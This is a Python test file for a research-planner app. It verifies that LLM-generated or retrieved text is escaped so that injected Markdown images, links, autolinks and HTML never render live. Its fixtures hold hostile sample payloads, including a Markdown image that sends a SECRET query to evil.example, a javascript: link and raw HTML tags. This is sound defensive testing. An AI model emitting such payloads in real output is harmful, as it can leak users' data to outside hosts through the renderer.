"""No live external image or link at any render point, and the idea check (offline).

Every LLM or retrieved text is escaped with escape_md before it is rendered, so injected
image / link syntax is literal text. These tests parse the rendered Markdown the way a
Markdown renderer does and assert that no image, link, autolink or HTML element results.
"""

from __future__ import annotations

import re
from typing import Any

import pytest
from card_fixtures import mia_request
from card_markdown import card_markdown
from card_model import build_card
from contract_factories import (
    assessment,
    closest_work_data,
    critic_finding,
    critic_report,
    design,
    design_out,
    gate1_request,
    plan_out,
    research_plan,
    research_report,
)
from gate1_model import build_gate1_view, gate1_markdown
from idea_check import check_idea, reword
from markdown_it import MarkdownIt
from progress_model import tool_view
from run_end import run_end_markdown

from mlsec_planner.agent.planner.autolink_check import autolinks
from mlsec_planner.config import get_settings

IMG = "![x](https://evil.example/?q=SECRET)"
BAD_LINK = "[click](https://evil.example/a)"
JS_LINK = "[click](javascript:alert(1))"
BARE = "https://evil.example/leak"
WWW = "www.evil.example/leak"
MAIL = "bob@evil.example"
HTML = '<img src="https://evil.example/p.png"> <a href="https://evil.example">z</a>'
REF_LINK = "[click][r]\n\n[r]: https://evil.example/ref"
ANGLE = "<https://evil.example/angle>"
EURO = "€https://evil.example/euro"
EVIL = f"{IMG} {BAD_LINK} {JS_LINK} {REF_LINK} {ANGLE} {BARE} {WWW} {MAIL} {EURO} {HTML}"

_MD = MarkdownIt("commonmark").enable(["table", "strikethrough"])


def assert_no_live_link(md: str) -> None:
    """The rendered Markdown has no image, link or HTML node."""

    def walk(tokens: Any) -> None:
        for t in tokens:
            assert t.type not in {"image", "link_open", "html_inline", "html_block"}, t
            if t.children:
                walk(t.children)

    walk(_MD.parse(md))
    assert autolinks(md) == [], autolinks(md)  # what the Chainlit frontend would link
    # GFM autolink literals (needs linkify, not installed): scheme://, www., e-mail
    assert not re.search(r"(?<!\\)://|(?<!\\)\bwww\.|(?<!\\)@", md), "autolink literal"


def assert_safe(md: str) -> None:
    """Nothing the Chainlit frontend would autolink, and no live node in a Markdown parse."""
    assert autolinks(md) == [], autolinks(md)
    assert_no_live_link(md)


def test_checker_detects_a_live_image_and_link() -> None:
    with pytest.raises(AssertionError):
        assert_no_live_link(IMG)
    with pytest.raises(AssertionError):
        assert_no_live_link(BAD_LINK)
    with pytest.raises(AssertionError):
        assert_no_live_link("<https://evil.example>")
    for literal in (BARE, WWW, MAIL):  # GFM would autolink these
        with pytest.raises(AssertionError):
            assert_no_live_link(literal)


def assessment_with(overlap: str, difference: str, quote: str) -> Any:
    cw = closest_work_data(overlap=overlap, difference=difference)
    cw["quotes"][0]["quote"] = quote
    a = assessment()
    return a.model_copy(
        update={
            "judgement": a.judgement.model_copy(
                update={"closest_work": [type(a.judgement.closest_work[0])(**cw)]}
            )
        }
    )


def test_gate1_view_has_no_live_link() -> None:
    a = assessment_with(EVIL, EVIL, EVIL)
    plan = research_plan(
        idea=EVIL,
        plan=plan_out(
            restated_idea=f"{EVIL} restated idea text padding",
            key_terms=[EVIL],
            assumptions=[EVIL],
        ),
    )
    md = gate1_markdown(build_gate1_view(gate1_request(plan=plan, assessment=a, error=EVIL)))
    assert "evil.example" in md  # shown as literal text
    assert_safe(md)


def test_card_has_no_live_link() -> None:
    d = design_out().model_copy(
        update={
            "rationale": EVIL,
            "expected_outcome": EVIL,
            "falsified_if": EVIL,
            "threats_to_validity": [EVIL, EVIL],
        }
    )
    findings = [critic_finding(message=EVIL), critic_finding(message=EVIL, target="design")]
    req = mia_request(
        findings=findings,
        assessment=assessment_with(EVIL, EVIL, EVIL),
        design=design(design=d, estimate=None),
        critic=critic_report(findings=findings, overclaim_status="ok"),
    )
    md = card_markdown(build_card(req))
    assert "evil.example" in md
    assert_safe(md)


def test_run_end_report_has_no_live_link() -> None:
    report = research_report(idea=EVIL)
    state: Any = {"report": report, "status": "completed", "llm_calls": []}
    md = run_end_markdown(state)
    assert "evil.example" in md
    assert_no_live_link(md)


def test_progress_tool_output_has_no_live_link() -> None:
    view = tool_view("search_arxiv", {"query": EVIL}, {"papers": 1})
    assert_no_live_link("\n".join(view.lines))


# --------------------------------------------------------------------------- idea check


def test_reword_says_idea() -> None:
    assert reword("Please enter a question.") == "Please enter an idea."
    assert "idea" in reword("Your question is too long (3 characters; the limit is 2).")
    assert "question" not in reword("Please enter your question as text.")


@pytest.mark.parametrize("idea", ["", "   ", "x " * 3000, "a" * 300, "ok " + "b" * 250])
def test_check_idea_rejects(idea: str) -> None:
    res = check_idea(idea, get_settings())
    assert not res.ok and res.message and "question" not in res.message.lower()


def test_check_idea_normalizes() -> None:
    res = check_idea("MIA on​ TVAE", get_settings())
    assert res.ok and res.text == "MIA on TVAE"


async def test_invalid_idea_never_reaches_run_planner(monkeypatch: pytest.MonkeyPatch) -> None:
    import planner_chat

    sent: list[str] = []

    class Msg:
        def __init__(self, content: str = "", **_k: Any) -> None:
            self.content = content

        async def send(self) -> None:
            sent.append(self.content)

    calls: list[Any] = []

    async def fake_run(*a: Any, **k: Any) -> Any:
        calls.append(a)
        return {"status": "completed", "llm_calls": []}

    class Sink:
        replay_miss_seen = False

        async def close_all(self) -> None: ...

    monkeypatch.setattr(planner_chat.cl, "Message", Msg)
    monkeypatch.setattr(planner_chat.cl, "run_sync", None, raising=False)
    monkeypatch.setattr(planner_chat, "run_planner", fake_run)
    monkeypatch.setattr(planner_chat, "ProgressSink", lambda *_a, **_k: Sink())
    monkeypatch.setattr(planner_chat, "ChainlitLayer", lambda: None)
    await planner_chat.handle_idea("x " * 3000)
    await planner_chat.handle_idea("   ")
    assert calls == [] and len(sent) == 2 and all("idea" in s for s in sent)
    await planner_chat.handle_idea("MIA on​ TVAE")
    assert len(calls) == 1 and calls[0][1] == "MIA on TVAE"


# ------------------------------------------------- autolink-safe at every render point


def test_gate1_every_field_is_autolink_safe() -> None:
    plan = research_plan(idea=EVIL, plan=plan_out(restated_idea=f"{EVIL} padding text"))
    view = build_gate1_view(gate1_request(plan=plan, assessment=assessment(), error=EVIL))
    q = view.sub_questions[0].model_copy(
        update={"question": EVIL, "search_queries": [EVIL], "rationale": EVIL}
    )
    view = view.model_copy(
        update={
            "sub_questions": [q],
            "key_terms": [EVIL],
            "assumptions": [EVIL],
            "avoid_paper_ids": [EVIL],
            "verdict_label": EVIL,
            "confidence": EVIL,
        }
    )
    md = gate1_markdown(view)
    assert "evil.example" in md
    assert_safe(md)


def test_card_title_lead_and_parameter_cells_are_autolink_safe() -> None:
    card = build_card(mia_request())
    row = card.params[0].model_copy(
        update={
            k: EVIL
            for k in (
                "name",
                "label",
                "value",
                "bound",
                "range_text",
                "set_by",
                "rationale",
                "check",
                "check_plain",
            )
        }
        | {"group": "designer"}
    )
    card = card.model_copy(update={"title": EVIL, "lead": EVIL, "params": [row]})
    md = card_markdown(card)
    assert "evil.example" in md
    assert_safe(md)
    cell_line = next(ln for ln in md.splitlines() if ln.startswith("| ") and "evil" in ln)
    assert_safe(cell_line)


def test_card_pipe_in_cell_is_autolink_safe() -> None:
    card = build_card(mia_request())
    row = card.params[0].model_copy(
        update={"value": "a|https://evil.example/x|b@evil.example", "group": "designer"}
    )
    md = card_markdown(card.model_copy(update={"params": [row]}))
    assert_safe(md)


def test_sanitize_text_output_is_autolink_safe() -> None:
    from progress_model import sanitize_text

    for text in (EVIL, "see arXiv:2401.00001 and www.evil.example", "x@evil.example y"):
        assert autolinks(sanitize_text(text)) == []


def test_run_end_and_progress_are_autolink_safe() -> None:
    state: Any = {"report": research_report(idea=EVIL), "status": "completed", "llm_calls": []}
    assert_safe(run_end_markdown(state))
    view = tool_view("search_arxiv", {"query": EVIL}, {"papers": 1})
    assert autolinks("\n".join(view.lines)) == []


def test_closest_work_quotes_are_autolink_safe() -> None:
    plan = research_plan(idea="idea")
    md = gate1_markdown(
        build_gate1_view(gate1_request(plan=plan, assessment=assessment_with(EVIL, EVIL, EVIL)))
    )
    assert_safe(md)
    req = mia_request(assessment=assessment_with(EVIL, EVIL, EVIL))
    assert_safe(card_markdown(build_card(req)))


# ------------------------------------------------- P1: developer view, milestones, gate messages,
# ------------------------------------------------- text copies


def _evil_gate1_view() -> Any:
    a = assessment_with(EVIL, EVIL, EVIL)
    plan = research_plan(
        idea=EVIL,
        plan=plan_out(restated_idea=f"{EVIL} padding text", key_terms=[EVIL], assumptions=[EVIL]),
    )
    view = build_gate1_view(gate1_request(plan=plan, assessment=a, error=EVIL))
    q = view.sub_questions[0].model_copy(
        update={"question": EVIL, "search_queries": [EVIL], "rationale": EVIL}
    )
    return view.model_copy(
        update={
            "sub_questions": [q],
            "avoid_paper_ids": [EVIL],
            "verdict_label": EVIL,
            "confidence": EVIL,
        }
    )


def test_gate1_developer_view_is_autolink_safe() -> None:
    md = gate1_markdown(_evil_gate1_view(), developer=True)
    assert "evil.example" in md
    assert_safe(md)


def test_card_developer_view_is_autolink_safe() -> None:
    card = build_card(mia_request(assessment=assessment_with(EVIL, EVIL, EVIL)))
    row = card.params[0].model_copy(
        update={
            k: EVIL for k in ("name", "label", "value", "bound", "range_text", "set_by", "check")
        }
        | {"group": "designer"}
    )
    card = card.model_copy(update={"title": EVIL, "lead": EVIL, "params": [row], "error": EVIL})
    md = card_markdown(card, developer=True)
    assert "evil.example" in md
    assert_safe(md)
    for line in md.splitlines():
        if "evil" in line:
            assert_safe(line)


def test_gate_messages_with_a_hostile_error_are_autolink_safe() -> None:
    from card_markdown import actions_text as card_actions_text
    from gate1_model import actions_text as gate1_actions_text

    assert_safe(gate1_actions_text(_evil_gate1_view()))
    card = build_card(mia_request()).model_copy(update={"error": EVIL})
    text = card_actions_text(card)
    assert "evil.example" in text
    assert_safe(text)


def test_milestones_are_autolink_safe() -> None:
    import milestones
    from gate1_model import verdict_head

    head = verdict_head(EVIL)
    for line in (
        milestones.verdict_line(head),
        milestones.search_finished(3, 27),
        milestones.sent_back(1, 2),
        milestones.PLAN_APPROVED,
        milestones.IDEA_REFINED,
        milestones.DESIGN_ANYWAY,
        milestones.EXPERIMENT_APPROVED,
    ):
        assert_safe(line)
    assert "evil.example" in milestones.verdict_line(head)  # shown as literal text


async def test_text_copies_reach_the_step_autolink_safe(monkeypatch: pytest.MonkeyPatch) -> None:
    import card_render
    import chainlit as cl
    import gate1_render

    sent: list[tuple[str, str]] = []

    class FakeStep:
        def __init__(self, name: str = "", **_k: Any) -> None:
            self.name = name
            self.output = ""

        async def send(self) -> None:
            sent.append((self.name, self.output))

    monkeypatch.setattr(cl, "Step", FakeStep)
    monkeypatch.setattr(card_render, "card_elements", lambda card, developer=False: [])
    await gate1_render.send_plan_copy(_evil_gate1_view(), developer=False)
    card = build_card(mia_request(assessment=assessment_with(EVIL, EVIL, EVIL)))
    await card_render.show_card(card.model_copy(update={"title": EVIL, "lead": EVIL}))
    assert [n for n, _ in sent] == [
        "Research plan and verdict - text copy",
        "Experiment plan - text copy",
    ]
    for _, md in sent:
        assert "evil.example" in md
        assert_safe(md)
